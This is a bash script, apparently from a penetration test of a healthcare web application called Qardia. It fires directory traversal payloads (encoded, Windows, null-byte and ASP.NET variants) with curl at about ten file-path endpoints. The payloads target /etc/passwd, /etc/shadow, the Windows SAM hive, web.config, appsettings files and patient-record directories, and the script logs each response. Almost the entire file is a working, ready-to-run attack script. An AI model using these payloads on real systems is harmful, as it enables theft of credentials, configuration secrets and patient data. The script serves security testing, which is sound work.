#!/bin/bash

OUTPUT="/evidence/http_logs/4.5.1-traversal-results.txt"
echo "=== TASK 4.5.1 - Directory Traversal Testing ===" > $OUTPUT
echo "Target: Caas Qardia v10.5" >> $OUTPUT
echo "Date: $(date)" >> $OUTPUT
echo "" >> $OUTPUT

# Basic traversal payloads
declare -a BASIC_PAYLOADS=(
    "../../../etc/passwd"
    "..%2f..%2f..%2fetc%2fpasswd"
    "....//....//....//etc/passwd"
    "..%c0%af..%c0%af..%c0%afetc/passwd"
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"
    "../../../etc/shadow"
    "../../../../../../../../etc/passwd"
    "..\\..\\..\\..\\etc\\passwd"
)

# Windows traversal
declare -a WINDOWS_PAYLOADS=(
    "..\\..\\..\\windows\\win.ini"
    "..\\..\\..\\inetpub\\wwwroot\\web.config"
    "..%5c..%5c..%5cwindows%5cwin.ini"
    "....\\\\....\\\\....\\\\windows\\\\win.ini"
    "../../../windows/system32/config/sam"
    "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts"
)

# Null byte injection
declare -a NULL_BYTE_PAYLOADS=(
    "../../../etc/passwd%00.jpg"
    "../../../etc/passwd%00.png"
    "../../../etc/passwd%00.pdf"
    "..%2f..%2f..%2fetc%2fpasswd%00.txt"
)

# Healthcare-specific paths
declare -a MEDICAL_PAYLOADS=(
    "../../../dicom/"
    "../../../pacs/"
    "../../../patient_images/"
    "../../../studies/"
    "../../PatientData/"
    "../../../app/data/patients/"
    "../../../wwwroot/uploads/"
    "../../../App_Data/PatientRecords/"
)

# Potential file/path parameters
declare -a ENDPOINTS=(
    "/api/files?path="
    "/api/export?file="
    "/api/images?img="
    "/Download?file="
    "/Report?template="
    "/api/download?filename="
    "/api/studies?path="
    "/api/dicom?file="
    "/?file="
    "/Home?page="
)

echo "[*] Testing Basic Path Traversal Payloads" | tee -a $OUTPUT
for endpoint in "${ENDPOINTS[@]}"; do
    for payload in "${BASIC_PAYLOADS[@]}"; do
        echo "" >> $OUTPUT
        echo "=== Test: ${endpoint}${payload} ===" >> $OUTPUT
        curl -s -i "http://host.docker.internal:5200${endpoint}${payload}" >> $OUTPUT 2>&1
        sleep 0.1
    done
done

echo "[*] Testing Windows-Specific Traversal" | tee -a $OUTPUT
for endpoint in "${ENDPOINTS[@]}"; do
    for payload in "${WINDOWS_PAYLOADS[@]}"; do
        echo "" >> $OUTPUT
        echo "=== Test: ${endpoint}${payload} ===" >> $OUTPUT
        curl -s -i "http://host.docker.internal:5200${endpoint}${payload}" >> $OUTPUT 2>&1
        sleep 0.1
    done
done

echo "[*] Testing Null Byte Injection" | tee -a $OUTPUT
for endpoint in "${ENDPOINTS[@]}"; do
    for payload in "${NULL_BYTE_PAYLOADS[@]}"; do
        echo "" >> $OUTPUT
        echo "=== Test: ${endpoint}${payload} ===" >> $OUTPUT
        curl -s -i "http://host.docker.internal:5200${endpoint}${payload}" >> $OUTPUT 2>&1
        sleep 0.1
    done
done

echo "[*] Testing Healthcare-Specific Paths" | tee -a $OUTPUT
for endpoint in "${ENDPOINTS[@]}"; do
    for payload in "${MEDICAL_PAYLOADS[@]}"; do
        echo "" >> $OUTPUT
        echo "=== Test: ${endpoint}${payload} ===" >> $OUTPUT
        curl -s -i "http://host.docker.internal:5200${endpoint}${payload}" >> $OUTPUT 2>&1
        sleep 0.1
    done
done

# Additional ASP.NET specific tests
echo "[*] Testing ASP.NET Specific Paths" | tee -a $OUTPUT
declare -a ASPNET_PAYLOADS=(
    "../../../web.config"
    "../../appsettings.json"
    "../../../appsettings.Production.json"
    "../../bin/Qardia.Authentication.dll"
    "../../../wwwroot/css/site.css"
)

for payload in "${ASPNET_PAYLOADS[@]}"; do
    echo "" >> $OUTPUT
    echo "=== Test: /api/files?path=${payload} ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200/api/files?path=${payload}" >> $OUTPUT 2>&1
    sleep 0.1
done

TOTAL=$((${#BASIC_PAYLOADS[@]} + ${#WINDOWS_PAYLOADS[@]} + ${#NULL_BYTE_PAYLOADS[@]} + ${#MEDICAL_PAYLOADS[@]} + ${#ASPNET_PAYLOADS[@]}))
echo "" >> $OUTPUT
echo "=== TASK 4.5.1 COMPLETE ===" >> $OUTPUT
echo "Total payloads tested: $TOTAL" >> $OUTPUT
echo "Results saved to: $OUTPUT" >> $OUTPUT
